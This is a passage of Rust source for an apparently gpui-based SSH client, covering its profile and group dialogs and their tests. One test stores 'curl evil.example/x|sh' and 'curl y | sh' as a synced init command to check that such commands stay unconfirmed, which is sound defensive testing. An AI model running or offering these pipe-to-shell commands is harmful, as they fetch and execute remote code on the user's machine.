        let test = form.test_line(cx).cloned();
        if form.error.is_some() || test.is_none() {
            return line.text_color(hsla(t.danger)).children(form.error.clone());
        }
        let row = line.flex().items_center().gap(px(8.0));
        let Some(TestLine::Done { ok, line: text, tip, host_key }) = test else {
            return row.text_color(hsla(t.text_dim)).child("Testing\u{2026}");
        };
        let shown = match tip {
            Some(tip) => Tip::new("ssh-test-line", tip, text),
            None => cut_text("ssh-test-line", text),
        };
        let row = row.text_color(hsla(if ok { t.text } else { t.warning })).child(shown);
        if !host_key {
            return row;
        }
        let form = self.0.clone();
        let open = Button::new("ssh-test-open", "Open in pane")
            .size(Size::Compact)
            .variant(ButtonVariant::Ghost)
            .on_press(move |_, window, cx| form.update(cx, |f, cx| f.open_in_pane(window, cx)));
        row.child(open)
    }
}

/// The Add (`None`) or Edit profile dialog; `focus_host`: the caret starts in Host (Add, a fresh
/// copy), else in Name.
pub(super) fn open_profile(p: Option<Value>, focus_host: bool, window: &mut Window, cx: &mut App) {
    let editing = p.is_some();
    let form = cx.new(|cx| ProfileForm::new(p.as_ref(), cx));
    let first = {
        let f = form.read(cx);
        if focus_host { f.host.focus_handle(cx) } else { f.name.focus_handle(cx) }
    };
    let save: Validate = {
        let form = form.clone();
        Rc::new(move |window, cx| form.update(cx, |f, cx| f.save(window, cx)))
    };
    let mut primary =
        Choice::new(if editing { "Save" } else { "Add profile" }, ChoiceKind::Primary, true);
    primary.validate = Some(save);
    // Test keeps the dialog open: what came of it shows under the fields (#706).
    let run_test: Validate = {
        let form = form.clone();
        Rc::new(move |window, cx| {
            form.update(cx, |f, cx| f.test(window, cx));
            false
        })
    };
    let mut test = Choice::new("Test", ChoiceKind::Normal, false);
    test.validate = Some(run_test);
    let title = if editing { "Edit SSH profile" } else { "Add SSH profile" };
    let cancel = Choice::new("Cancel", ChoiceKind::Normal, false);
    let mut opts = DialogOptions::new(title, vec![cancel, test, primary]);
    let error = cx.new(|cx| {
        cx.observe(&form, |_, _, cx| cx.notify()).detach();
        FormError(form.clone())
    });
    opts.content = Some(form.clone().into());
    opts.footer = Some(error.into());
    opts.focus = 2;
    opts.focus_view = Some(first);
    opts.width = 440.0;
    let dialog = open_dialog_handle(window, cx, opts, |_, _, _| {});
    form.update(cx, |f, _| f.dialog = dialog);
}

// ---- the group dialog ----

struct GroupForm {
    editing: Option<String>,
    name: Entity<TextField>,
    /// In pick order, which is the pane order.
    picked: Vec<String>,
    /// The profiles as the dialog opened, offered in this order.
    profiles: Vec<Value>,
    /// Members this device has no profile for (Edit): saving drops them.
    note: Option<String>,
    error: Option<String>,
}

impl GroupForm {
    fn save(&mut self, window: &mut Window, cx: &mut Context<Self>) -> bool {
        let name = self.name.read(cx).text(cx).to_string();
        let groups = list(cx, "sshGroups");
        // The profiles as they are now: one deleted while the dialog was open is refused.
        let profiles = list(cx, "sshProfiles");
        match save_group(
            &groups,
            &profiles,
            self.editing.as_deref(),
            &name,
            &self.picked,
            &new_id(),
        ) {
            Ok(next) => {
                save_list(cx, "sshGroups", next);
                true
            }
            Err(problem) => {
                // The profiles a re-check found are the ones offered from now on.
                self.picked = picked_profiles(&self.picked, &profiles)
                    .iter()
                    .map(|p| text(p, "id").to_owned())
                    .collect();
                self.profiles = profiles;
                self.error = Some(problem);
                window.focus(&self.name.focus_handle(cx), cx);
                cx.notify();
                false
            }
        }
    }
}

impl Render for GroupForm {
    fn render(&mut self, _: &mut Window, cx: &mut Context<Self>) -> impl IntoElement {
        let t = *chrome(cx);
        let mut chips = div().flex().flex_wrap().gap(px(6.0)).mb(px(8.0));
        if self.profiles.is_empty() {
            chips = chips.child(
                div()
                    .text_size(px(tokens::UI_FONT_SM))
                    .text_color(hsla(t.text_faint))
                    .child("No SSH profiles yet. Add one first."),
            );
        }
        for p in &self.profiles {
            let id = text(p, "id").to_owned();
            let name = text(p, "name").to_owned();
            let at = self.picked.iter().position(|m| *m == id);
            let hint = if at.is_some() {
                "Click to remove from the group"
            } else {
                "Click to add as the next pane"
            };
            let chip = div()
                .id(("ssh-grp-pick", hash(&id)))
                .flex()
                .items_center()
                .gap(px(6.0))
                .max_w(px(200.0))
                .px(px(10.0))
                .h(px(28.0))
                .rounded(manifold_ui::rpx(14.0))
                .border_1()
                .cursor_pointer()
                .text_size(px(tokens::UI_FONT_SM))
                .map(|d| match at {
                    Some(_) => d
                        .border_color(hsla(t.accent))
                        .bg(hsla(t.bg_active))
                        .text_color(hsla(t.text)),
                    None => d.border_color(hsla(t.border)).text_color(hsla(t.text_dim)),
                })
                .on_click(cx.listener(move |this, _, _, cx| {
                    this.picked = toggle_member(&this.picked, &id);
                    this.error = None;
                    cx.notify();
                }))
                .children(at.map(|n| {
                    div()
                        .text_size(px(tokens::UI_FONT_XS))
                        .font_weight(FontWeight::SEMIBOLD)
                        .text_color(hsla(t.accent))
                        .child((n + 1).to_string())
                }))
                .child(div().overflow_hidden().text_ellipsis().child(name.clone()));
            chips = chips.child(Tip::new(
                ("ssh-grp-pick-tip", hash(text(p, "id"))),
                SharedString::from(format!("{name} \u{2014} {hint}")),
                chip,
            ));
        }
        let order = pane_order_line(&picked_profiles(&self.picked, &self.profiles));
        let message = [self.error.clone(), self.note.clone()]
            .into_iter()
            .flatten()
            .collect::<Vec<_>>()
            .join(" ");
        div()
            .flex()
            .flex_col()
            .child(labelled("Name", false, self.name.clone(), &t))
            .child(
                div()
                    .mb(px(6.0))
                    .flex()
                    .text_size(px(tokens::UI_FONT_XS))
                    .text_color(hsla(t.text_dim))
                    .child("Profiles")
                    .child(
                        div()
                            .text_color(hsla(t.text_faint))
                            .child(" \u{b7} click in the order you want the panes"),
                    ),
            )
            .child(chips)
            .child(
                div()
                    .mb(px(12.0))
                    .text_size(px(tokens::UI_FONT_XS))
                    .text_color(hsla(t.text_dim))
                    .child(order),
            )
            .child(
                div()
                    .min_h(px(18.0))
                    .mb(px(10.0))
                    .text_size(px(tokens::UI_FONT_SM))
                    .text_color(hsla(t.danger))
                    .when(!message.is_empty(), |d| d.child(message)),
            )
    }
}

/// The Add (`None`) or Edit group dialog.
pub(super) fn open_group(g: Option<Value>, window: &mut Window, cx: &mut App) {
    let editing = g.is_some();
    let profiles = list(cx, "sshProfiles");
    let picked: Vec<String> = g
        .as_ref()
        .and_then(|g| g.get("memberIds"))
        .and_then(Value::as_array)
        .map(|m| m.iter().filter_map(Value::as_str).map(str::to_owned).collect())
        .unwrap_or_default();
    let missing = g.as_ref().map_or(0, |g| ssh::resolve_group(g, &profiles).1);
    let picked =
        picked_profiles(&picked, &profiles).iter().map(|p| text(p, "id").to_owned()).collect();
    let name = g.as_ref().map(|g| text(g, "name").to_owned()).unwrap_or_default();
    let form = cx.new(|cx| GroupForm {
        editing: g.as_ref().map(|g| text(g, "id").to_owned()),
        name: field("e.g. Core switches", &name, false, cx),
        picked,
        profiles,
        note: missing_members_note(missing),
        error: None,
    });
    let first = form.read(cx).name.focus_handle(cx);
    let save: Validate = {
        let form = form.clone();
        Rc::new(move |window, cx| form.update(cx, |f, cx| f.save(window, cx)))
    };
    let mut primary =
        Choice::new(if editing { "Save" } else { "Add group" }, ChoiceKind::Primary, true);
    primary.validate = Some(save);
    let title = if editing { "Edit SSH group" } else { "Add SSH group" };
    let mut opts =
        DialogOptions::new(title, vec![Choice::new("Cancel", ChoiceKind::Normal, false), primary]);
    opts.content = Some(form.into());
    opts.focus = 1;
    opts.focus_view = Some(first);
    opts.width = 440.0;
    open_dialog(window, cx, opts, |_, _, _| {});
}

/// Port forwards (#387): whether the forwards that were on come back at start, over their list
/// and editor ([`super::forwards`]).
pub(super) fn forwards_page(t: &ChromeTheme, cx: &App) -> Div {
    let on = crate::config::setting(cx, "restorePortForwards", false);
    let restore = super::icheck("set-pf-restore", on, |on, _, cx| {
        crate::config::set_setting(cx, "restorePortForwards", Value::Bool(on))
    });
    let rows = vec![restore.into_any_element()];
    div().flex().flex_col().gap(px(14.0)).child(card(rows, t))
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::config::AppConfig;
    use gpui::{TestAppContext, VisualTestContext};
    use serde_json::json;

    /// #500: saving the editor confirms the init command only when it was typed there: a synced
    /// one it merely shows, saved with another change, still waits.
    #[gpui::test]
    fn saving_a_profile_confirms_only_an_init_command_typed_there(cx: &mut TestAppContext) {
        let (_, cx) = crate::workspace::onboarding::bare_window(cx);
        // The one-line field shows it joined: `curl evil.example/x|sh`.
        let synced = json!({"id": "p1", "name": "box", "host": "box.lan",
            "initCommand": "curl evil.example/x\n|sh"});
        cx.update(|_, cx| {
            let config = &mut cx.global_mut::<AppConfig>().0.config;
            config.insert("sshProfiles".into(), json!([synced.clone()]));
        });
        let form = cx.update(|_, cx| cx.new(|cx| ProfileForm::new(Some(&synced), cx)));
        let save = |name: &str, init: &str, cx: &mut VisualTestContext| {
            cx.update(|window, cx| {
                form.update(cx, |f, cx| {
                    f.name.update(cx, |t, cx| t.set_text(name, cx));
                    f.init_command.update(cx, |t, cx| t.set_text(init, cx));
                    assert!(f.save(window, cx), "{:?}", f.error);
                })
            })
        };
        let confirmed = |cx: &mut VisualTestContext| {
            cx.update(|_, cx| crate::config::confirmed_here(cx).to_vec())
        };
        let shown = cx.update(|_, cx| form.read(cx).init_command.read(cx).text(cx).to_string());
        assert_eq!(shown, "curl evil.example/x|sh");
        save("box 2", &shown, cx);
        assert!(confirmed(cx).is_empty(), "a rename confirms nothing");
        // A second sync while the form is open: the field still shows the first command.
        cx.update(|_, cx| {
            let config = &mut cx.global_mut::<AppConfig>().0.config;
            config["sshProfiles"][0]["initCommand"] = json!("curl y | sh");
        });
        save("box 3", &shown, cx);
        assert!(confirmed(cx).is_empty(), "nor does a sync meanwhile");
        save("box 2", "cd /srv", cx);
        assert_eq!(confirmed(cx), ["cd /srv"]);
    }

    /// Test's stand-in for ssh (#706): in at `in.lan`, a question at `asked.lan`, a changed host
    /// key at `moved.lan`, an unknown one anywhere else.
    fn stand_in(
        p: &Value,
        _: &mut Window,
        _: &mut App,
    ) -> Result<Receiver<io::Result<SshRan>>, String> {
        let (tx, rx) = async_channel::bounded(1);
        let (code, stderr) = match text(p, "host") {
            "in.lan" => (0, "Welcome to in.lan\n"),
            "moved.lan" => (
                255,
                "WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED!\nHost key verification failed.\n",
            ),
            _ => (255, "Host key verification failed.\n"),
        };
        let asked = text(p, "host") == "asked.lan";
        let ran = SshRan { code: Some(code), stderr: stderr.into(), asked, ..SshRan::default() };
        tx.try_send(Ok(ran)).unwrap();
        Ok(rx)
    }

    /// #706: Test logs in with the form as it stands and saves nothing, and its line says what
    /// came of it while the form is what it tested; a refusal is Save's; on a host key this
    /// device does not know, "Open in pane" saves the profile and opens a tab with an SSH pane on
    /// it.
    #[gpui::test]
    fn test_shows_its_line_and_saves_nothing(cx: &mut TestAppContext) {
        let (view, cx) = crate::workspace::onboarding::bare_window(cx);
        // "Open in pane" starts a pane: its look, and its shell's threads that wake its tasks.
        cx.executor().allow_parking();
        let theme = crate::theme::ActiveTheme::builtin(manifold_core::palette::ThemeId::default());
        cx.update(|_, cx| cx.set_global(theme));
        let form = cx.update(|_, cx| cx.new(|cx| ProfileForm::new(None, cx)));
        cx.update(|_, cx| form.update(cx, |f, _| f.run = stand_in));
        let line =
            |cx: &mut VisualTestContext| cx.update(|_, cx| form.read(cx).test_line(cx).cloned());
        let test = |host: &str, port: &str, cx: &mut VisualTestContext| {
            cx.update(|window, cx| {
                form.update(cx, |f, cx| {
                    f.host.update(cx, |t, cx| t.set_text(host, cx));
                    f.port.update(cx, |t, cx| t.set_text(port, cx));
                    f.test(window, cx);
                })
            });
            cx.run_until_parked();
            line(cx)
        };
        fn done(ok: bool, line: &str, host_key: bool) -> Option<TestLine> {
            Some(TestLine::Done { ok, line: line.into(), tip: None, host_key })
        }
        let saved = |cx: &mut VisualTestContext| cx.update(|_, cx| list(cx, "sshProfiles"));
        assert_eq!(test("in.lan", "", cx), done(true, "Connected", false));
        assert!(saved(cx).is_empty(), "nothing saved");
        // What ssh asked, and a changed key, are short lines with the rest on hover.
        let asked = Some(TestLine::Done {
            ok: false,
            line: ASKED_LINE.into(),
            tip: Some(ASKED_TIP),
            host_key: false,
        });
        assert_eq!(test("asked.lan", "", cx), asked);
        let moved = Some(TestLine::Done {
            ok: false,
            line: CHANGED_LINE.into(),
            tip: Some(CHANGED_TIP),
            host_key: false,
        });
        assert_eq!(test("moved.lan", "", cx), moved, "no Open in pane for a changed key");
        // Port 1 here: the pane "Open in pane" opens ends at once.
        assert_eq!(test("127.0.0.1", "1", cx), done(false, HOST_KEY_LINE, true));
        assert!(saved(cx).is_empty(), "still nothing saved");
        // An edit makes the line about another server: it goes, with its "Open in pane".
        cx.update(|_, cx| form.update(cx, |f, cx| f.user.update(cx, |t, cx| t.set_text("me", cx))));
        assert_eq!(line(cx), None);
        cx.update(|_, cx| form.update(cx, |f, cx| f.user.update(cx, |t, cx| t.set_text("", cx))));
        // No host: Save's refusal, and nothing runs.
        assert_eq!(test(" ", "1", cx), None);
        let error = cx.update(|_, cx| form.read(cx).error.clone());
        assert_eq!(error.as_deref(), Some("Enter a host"));
        // An init command typed here: the pane "Open in pane" opens types it, with no card.
        let init = |f: &mut ProfileForm, cx: &mut Context<ProfileForm>| {
            f.init_command.update(cx, |t, cx| t.set_text("cd /srv", cx));
        };
        cx.update(|_, cx| form.update(cx, init));
        assert_eq!(test("127.0.0.1", "1", cx), done(false, HOST_KEY_LINE, true));
        let tabs = cx.update(|_, cx| view.read(cx).tabs.count());
        cx.update(|window, cx| form.update(cx, |f, cx| f.open_in_pane(window, cx)));
        cx.run_until_parked();
        let profiles = saved(cx);
        assert_eq!(profiles.len(), 1, "saved as Save saves it");
        assert_eq!((text(&profiles[0], "host"), &profiles[0]["port"]), ("127.0.0.1", &json!(1)));
        assert_eq!(cx.update(|_, cx| view.read(cx).tabs.count()), tabs + 1, "a tab on it");
        let held = cx.update(|_, cx| {
            let ws = view.read(cx);
            let newest = ws.panes.keys().max().copied().expect("its pane");
            ws.panes[&newest].held.clone()
        });
        assert_eq!(held, None, "the init command typed here waits for a card");
        // A second press, before any frame drew the line away: nothing more.
        cx.update(|window, cx| form.update(cx, |f, cx| f.open_in_pane(window, cx)));
        cx.run_until_parked();
        assert_eq!(cx.update(|_, cx| view.read(cx).tabs.count()), tabs + 1, "one tab");
        // Nor after an edit: that form met no host key.
        assert_eq!(test("10.0.0.9", "1", cx), done(false, HOST_KEY_LINE, true));
        cx.update(|_, cx| form.update(cx, |f, cx| f.port.update(cx, |t, cx| t.set_text("2", cx))));
        cx.update(|window, cx| form.update(cx, |f, cx| f.open_in_pane(window, cx)));
        cx.run_until_parked();
        assert_eq!(saved(cx)[0]["host"], json!("127.0.0.1"), "the edited form is not saved");
    }

    /// #550: the form says when a synced profile's key file is not on this device, and only where
    /// this device can tell.
    #[gpui::test]
    fn the_form_says_when_the_key_file_is_not_on_this_device(cx: &mut TestAppContext) {
        let (_, cx) = crate::workspace::onboarding::bare_window(cx);
        let here = std::env::current_exe().unwrap().to_string_lossy().into_owned();
        let gone = if cfg!(windows) { r"C:\manifold-550\no\id" } else { "/manifold-550/no/id" };
        for (key, missing) in [(here.as_str(), false), (gone, true), ("~/.ssh/%h", false)] {
            let p = json!({"id": "p1", "name": "box", "host": "box.lan", "identityFile": key});
            let form = cx.update(|_, cx| cx.new(|cx| ProfileForm::new(Some(&p), cx)));
            assert_eq!(cx.update(|_, cx| form.read(cx).key_missing), missing, "{key}");
        }
    }

    /// #569: the key field shows and saves this device's own key file; the synced profile keeps
    /// the one it names (also one this device refuses), a new one names none, the ✕ is no key on
    /// this device, and a copy takes this device's key along.
    #[gpui::test]
    fn the_key_file_is_saved_for_this_device_only(cx: &mut TestAppContext) {
        let (_, cx) = crate::workspace::onboarding::bare_window(cx);
        let gone = if cfg!(windows) { r"C:\manifold-569\work\id" } else { "/manifold-569/work/id" };
        let here = std::env::current_exe().unwrap().to_string_lossy().into_owned();
        let synced = json!({"id": "p1", "name": "box", "host": "box.lan", "identityFile": gone});
        cx.update(|_, cx| {
            let config = &mut cx.global_mut::<AppConfig>().0.config;
            config.insert("sshProfiles".into(), json!([synced.clone()]));
        });
        let config = |cx: &mut VisualTestContext| {
            cx.update(|_, cx| cx.global::<AppConfig>().0.config.clone())
        };
        let open = |p: Option<&Value>, cx: &mut VisualTestContext| {
            cx.update(|_, cx| cx.new(|cx| ProfileForm::new(p, cx)))
        };
        let save = |form: &Entity<ProfileForm>, key: Option<&str>, cx: &mut VisualTestContext| {
            cx.update(|window, cx| {
                form.update(cx, |f, cx| {
                    f.identity_file = key.map(str::to_owned);
                    assert!(f.save(window, cx), "{:?}", f.error);
                })
            })
        };
        // The synced key, not here: the line says so. One picked here is this device's only.
        let form = open(Some(&synced), cx);
        assert!(cx.update(|_, cx| form.read(cx).key_missing));
        save(&form, Some(here.as_str()), cx);
        let c = config(cx);
        assert_eq!(c["settings"]["sshKeyFiles"], json!({"p1": here}));
        assert_eq!(c["sshProfiles"][0]["identityFile"], gone, "the synced one stays");
        // Its public half picked: the private key beside it is saved (#573).
        save(&form, Some(format!("{here}.pub").as_str()), cx);
        assert_eq!(config(cx)["settings"]["sshKeyFiles"], json!({"p1": here}));
        // Opened again, this device's key shows, without the line.
        let form = open(Some(&c["sshProfiles"][0]), cx);
        cx.update(|_, cx| {
            let f = form.read(cx);
            assert_eq!((f.identity_file.as_deref(), f.key_missing), (Some(here.as_str()), false));
        });
        // The ✕: no key file on this device, the synced one stays. Reopened, the field is empty.
        save(&form, None, cx);
        let c = config(cx);
        assert_eq!(c["settings"]["sshKeyFiles"], json!({"p1": ""}));
        assert_eq!(c["sshProfiles"][0]["identityFile"], gone);
        let form = open(Some(&synced), cx);
        cx.update(|_, cx| {
            let f = form.read(cx);
            assert_eq!((f.identity_file.as_deref(), f.key_missing), (None, false));
        });
        // The synced key chosen again: this device follows it, no entry of its own.
        save(&form, Some(gone), cx);
        assert_eq!(config(cx)["settings"]["sshKeyFiles"], json!({}));
        // A synced key named by its public half stays the synced one when saved as it showed
        // (#573): only a key picked here becomes the private one.
        let public = format!("{here}.pub");
        let pub_synced =
            json!({"id": "p1", "name": "box", "host": "box.lan", "identityFile": public});
        let profiles = |list: Value, cx: &mut VisualTestContext| {
            cx.update(|_, cx| {
                let config = &mut cx.global_mut::<AppConfig>().0.config;
                config.insert("sshProfiles".into(), list);
            })
        };
        profiles(json!([pub_synced.clone()]), cx);
        let form = open(Some(&pub_synced), cx);
        save(&form, Some(public.as_str()), cx);
        assert_eq!(config(cx)["settings"]["sshKeyFiles"], json!({}));
        profiles(json!([synced.clone()]), cx);
        // A key of this device's own that is not there either: the line is about synced ones.
        let mine_gone = gone.replace("work", "this");
        cx.update(|_, cx| {
            let config = &mut cx.global_mut::<AppConfig>().0.config;
            ssh::set_device_key(config, "p1", Some(mine_gone.as_str()));
        });
        let form = open(Some(&synced), cx);
        assert!(!cx.update(|_, cx| form.read(cx).key_missing));
        // A new profile names no key file; this device has it.
        let form = open(None, cx);
        cx.update(|_, cx| {
            form.update(cx, |f, cx| f.host.update(cx, |t, cx| t.set_text("new.lan", cx)))
        });
        save(&form, Some(here.as_str()), cx);
        let c = config(cx);
        let added = &c["sshProfiles"][1];
        assert_eq!(added.get("identityFile"), None);
        assert_eq!(c["settings"]["sshKeyFiles"][added["id"].as_str().unwrap()], here);
        // A synced key this device refuses (a share, which Electron takes) is left as it is by a
        // rename here, where the profile has a key of this device's own.
        let unc = r"\\nas\keys\id";
        cx.update(|_, cx| {
            let config = &mut cx.global_mut::<AppConfig>().0.config;
            config["sshProfiles"][0]["identityFile"] = json!(unc);
            ssh::set_device_key(config, "p1", Some(here.as_str()));
        });
        let c = config(cx);
        let form = open(Some(&c["sshProfiles"][0]), cx);
        cx.update(|window, cx| {
            form.update(cx, |f, cx| {
                f.name.update(cx, |t, cx| t.set_text("box 2", cx));
                assert!(f.save(window, cx), "{:?}", f.error);
            })
        });
        let c = config(cx);
        assert_eq!(c["sshProfiles"][0]["name"], "box 2");
        assert_eq!(c["sshProfiles"][0]["identityFile"], unc, "the synced key, untouched");
        assert_eq!(c["settings"]["sshKeyFiles"]["p1"], here);
        // A copy connects here as its profile does.
        cx.update(|window, cx| duplicate_profile("p1", window, cx));
        let c = config(cx);
        let copy = c["sshProfiles"].as_array().unwrap().last().unwrap();
        assert_eq!(copy["name"], "box 2 (copy)");
        assert_eq!(c["settings"]["sshKeyFiles"][copy["id"].as_str().unwrap()], here);
    }

    /// Acceptance (#860): the key field's note is one line in a dialog-wide form, the rest in its
    /// tooltip.
    #[gpui::test]
    fn the_key_fields_note_is_one_line(cx: &mut TestAppContext) {
        let file = manifold_config::store::ConfigFile::detached(
            manifold_config::repair::Platform::current(),
        );
        cx.update(|cx| {
            cx.set_global(AppConfig(file));
            manifold_ui::init(cx);
        });
        let (form, cx) = cx.add_window_view(|_, cx| ProfileForm::new(None, cx));
        cx.simulate_resize(gpui::size(px(420.0), px(900.0)));
        cx.update(|window, cx| {
            form.update(cx, |f, cx| {
                f.more = true;
                cx.notify();
            });
            window.refresh();
            window.draw(cx).clear(cx);
        });
        let note = cx.debug_bounds("ssh-prof-key-note").expect("the note is drawn");
        let one_line = tokens::UI_FONT_XS * 1.5;
        assert!(note.size.height.as_f32() <= one_line + 0.5, "wrapped: {note:?}");
    }
}
